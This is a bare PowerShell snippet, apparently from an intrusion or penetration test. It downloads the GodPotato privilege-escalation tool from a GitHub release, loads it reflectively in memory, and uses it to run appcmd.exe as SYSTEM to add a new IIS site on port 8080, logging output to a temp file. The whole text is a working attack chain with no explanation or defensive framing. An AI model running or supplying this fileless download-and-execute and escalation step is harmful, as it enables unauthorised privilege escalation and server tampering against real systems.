$wc=New-Object Net.WebClient
$b=$wc.DownloadData("https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe")
$a=[Reflection.Assembly]::Load($b)
$a.EntryPoint.Invoke($null,@(,[string[]]@("-cmd","cmd /c C:\Windows\system32\inetsrv\appcmd.exe add site /name:REDACTED /id:9 /bindings:http/*:8080: /physicalPath:C:\inetpub\wwwroot > C:\Temp\addsite.txt 2>&1")))
